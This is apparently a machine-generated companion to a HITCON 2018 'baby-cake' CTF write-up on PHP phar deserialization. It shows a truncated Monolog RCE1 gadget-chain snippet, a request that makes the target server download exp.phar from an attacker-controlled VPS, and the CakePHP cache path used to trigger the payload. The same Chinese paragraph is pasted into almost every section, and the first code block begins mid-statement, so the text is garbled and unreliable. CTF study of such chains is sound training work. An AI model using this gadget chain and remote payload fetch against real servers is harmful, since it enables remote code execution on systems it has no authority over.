# hitcon-2018-baby-cake

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BEC570AA8F340CEB`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: Unserialization/hitcon-2018-baby-cake/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2018-baby-cake/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

服务器能像其他任意服务器发出请求 + 应用本身存在任意文件包含漏洞，是不是就让你想起了 2017 年 hitcon 的 baby\^h-master-php，正是利用 phar 反序列化。 那么应该如何生成 payload? 在 composer.json 我们发现了 "monolog/monolog": "^1.23"，而在 phpggc 中正好有 1.23 版本的 payload(Monolog RCE1)。因此直接修改 chain.php 如下： 运行后生成 exp.phar，放在 VPS 上，访问下载到服务器 然后找到 cache 位置 通过 POST 请求触发反序列化，读取 flag

## Concept

服务器能像其他任意服务器发出请求 + 应用本身存在任意文件包含漏洞，是不是就让你想起了 2017 年 hitcon 的 baby\^h-master-php，正是利用 phar 反序列化。 那么应该如何生成 payload? 在 composer.json 我们发现了 "monolog/monolog": "^1.23"，而在 phpggc 中正好有 1.23 版本的 payload(Monolog RCE1)。因此直接修改 chain.php 如下： 运行后生成 exp.phar，放在 VPS 上，访问下载到服务器 然后找到 cache 位置 通过 POST 请求触发反序列化，读取 flag

## Objective

Reproduce the documented solution for hitcon-2018-baby-cake and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- phar 反序列化
- phar 反序列化 (command 2)
- phar 反序列化 (command 3)

## Tools

file

## Phases

### analysis: phar 反序列化

服务器能像其他任意服务器发出请求 + 应用本身存在任意文件包含漏洞，是不是就让你想起了 2017 年 hitcon 的 baby\^h-master-php，正是利用 phar 反序列化。 那么应该如何生成 payload? 在 composer.json 我们发现了 "monolog/monolog": "^1.23"，而在 phpggc 中正好有 1.23 版本的 payload(Monolog RCE1)。因此直接修改 chain.php 如下： 运行后生成 exp.phar，放在 VPS 上，访问下载到服务器 然后找到 cache 位置 通过 POST 请求触发反序列化，读取 flag

```php
startBuffering();
        $p->setStub("");
        $p->addFromString("test.txt", "test");
        $p->setMetadata(new \Monolog\Handler\SyslogUdpHandler(new \Monolog\Handler\BufferHandler(['current', 'system'],[$code, 'level' => null])));
        $p->stopBuffering();
    }
}
```

### analysis: phar 反序列化 (command 2)

服务器能像其他任意服务器发出请求 + 应用本身存在任意文件包含漏洞，是不是就让你想起了 2017 年 hitcon 的 baby\^h-master-php，正是利用 phar 反序列化。 那么应该如何生成 payload? 在 composer.json 我们发现了 "monolog/monolog": "^1.23"，而在 phpggc 中正好有 1.23 版本的 payload(Monolog RCE1)。因此直接修改 chain.php 如下： 运行后生成 exp.phar，放在 VPS 上，访问下载到服务器 然后找到 cache 位置 通过 POST 请求触发反序列化，读取 flag

Documented artifact:
GET /?url=http://xxx.xxx.xxx.xxx/exp.phar

### analysis: phar 反序列化 (command 3)

服务器能像其他任意服务器发出请求 + 应用本身存在任意文件包含漏洞，是不是就让你想起了 2017 年 hitcon 的 baby\^h-master-php，正是利用 phar 反序列化。 那么应该如何生成 payload? 在 composer.json 我们发现了 "monolog/monolog": "^1.23"，而在 phpggc 中正好有 1.23 版本的 payload(Monolog RCE1)。因此直接修改 chain.php 如下： 运行后生成 exp.phar，放在 VPS 上，访问下载到服务器 然后找到 cache 位置 通过 POST 请求触发反序列化，读取 flag

```php
# config/paths.php
define('TMP', ROOT . DS . 'tmp' . DS);
define('CACHE', TMP . 'cache' . DS);

# src/controller/PagesController.php
private function _cache_dir($key){
    $ip = $this->request->getEnv('REMOTE_ADDR');
    $index = sprintf('mycache/%s/%s/', $ip, $key);
    return CACHE . $index;
}

# 最终路径为 /tmp/cache/mycache/ip/md5($url)/body.cache
```

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `Unserialization/hitcon-2018-baby-cake/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2018-baby-cake/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
